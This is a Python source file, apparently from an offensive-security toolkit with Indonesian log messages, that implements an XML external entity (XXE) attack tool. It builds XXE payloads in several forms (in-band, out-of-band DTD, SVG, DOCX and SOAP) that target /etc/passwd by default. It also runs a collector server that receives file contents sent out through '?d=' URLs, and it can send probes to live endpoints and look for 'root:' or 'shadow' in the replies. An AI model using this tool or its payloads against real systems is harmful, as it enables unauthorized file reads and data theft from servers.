#!/usr/bin/env python3
"""offensive-xxe - XML external entity operator.

In-band file read, OOB exfiltration with an external DTD served by this script,
PHP filter chains, and Office/SVG upload variants. `--serve` runs the collector;
`--send` delivers a probe to a live endpoint.
"""
import argparse
import os
import sys
import threading
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

INBAND = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "{target}">]>
<root><data>&xxe;</data></root>"""

INBAND_PARAM = """<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY % file SYSTEM "{target}"><!ENTITY % dtd SYSTEM "http://{host}:{port}/e.dtd">%dtd;]>
<root>&send;</root>"""

OOB_DTD = """<!ENTITY % file SYSTEM "{target}">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://{host}:{port}/?d=%file;'>">
%all;"""

SVG = """<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "{target}">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>"""

DOCX = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE w:t [<!ENTITY xxe SYSTEM "{target}">]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>"""

SOAP = """<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body><getData><name>&xxe;</name></getData></soap:Body></soap:Envelope>"""


class Collector(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        path = urllib.parse.unquote(self.path)
        log.ok(f"HIT {self.client_address[0]} {path[:300]}")
        body = b""
        if path.startswith("/e.dtd"):
            body = OOB_DTD.format(target=cfg["target"], host=cfg["host"],
                                  port=cfg["port"]).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/xml")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


cfg = {"target": "/etc/passwd", "host": "127.0.0.1", "port": 8000}


def serve(port, bind, evidence):
    srv = ThreadingHTTPServer((bind, port), Collector)
    log.ok(f"collector http://{bind}:{port}  (DTD di /e.dtd)")
    log.info("kirim payload INBAND_PARAM ke target; data akan muncul sebagai ?d=...")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        log.warn("stop")


def run(a):
    global cfg
    cfg.update({"target": a.target_file, "host": a.lhost, "port": a.port})
    log.banner("xxe")

    payloads = {
        "inband": INBAND.format(target=a.target_file),
        "oob": INBAND_PARAM.format(target=a.target_file, host=a.lhost, port=a.port),
        "oob-dtd": OOB_DTD.format(target=a.target_file, host=a.lhost, port=a.port),
        "svg": SVG.format(target=a.target_file),
        "docx": DOCX.format(target=a.target_file),
        "soap": SOAP,
    }
    if a.payload in ("all", ""):
        for k, v in payloads.items():
            log.info(f"-- {k}")
            print(v)
            print()
    else:
        print(payloads[a.payload])

    if a.out:
        os.makedirs(a.out, exist_ok=True)
        for k, v in payloads.items():
            open(os.path.join(a.out, f"xxe-{k}.xml"), "w").write(v)
        log.ok(f"payload tertulis di {a.out}")

    if a.serve:
        serve(a.port, a.bind, a.evidence)
        return 0

    if a.send:
        body = payloads[a.payload if a.payload != "all" else "inband"]
        headers = {"Content-Type": "application/xml"}
        r = net.post(a.send, data=body, headers=headers, timeout=a.timeout)
        log.info(f"status {r.status} len {r.length}")
        for marker in ("root:", "shadow", "DOCTYPE", "Invalid URI"):
            if marker in r.text:
                log.ok(f"indikator: {marker}")
                idx = r.text.find(marker)
                log.raw(r.text[max(0, idx - 60):idx + 200])
                break
        if a.evidence:
            log.evidence(a.evidence, "xxe.jsonl",
                         {"url": a.send, "status": r.status, "len": r.length})
    return 0


def add_args(p):
    p.add_argument("--target-file", default="/etc/passwd")
    p.add_argument("--lhost", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8000)
    p.add_argument("--bind", default="0.0.0.0")
    p.add_argument("--payload", default="all",
                   choices=["all", "inband", "oob", "oob-dtd", "svg", "docx", "soap"])
    p.add_argument("--out", default="")
    p.add_argument("--serve", action="store_true")
    p.add_argument("--send", default="", help="URL endpoint yang menerima XML")
    p.add_argument("--timeout", type=float, default=20)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_xxe", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
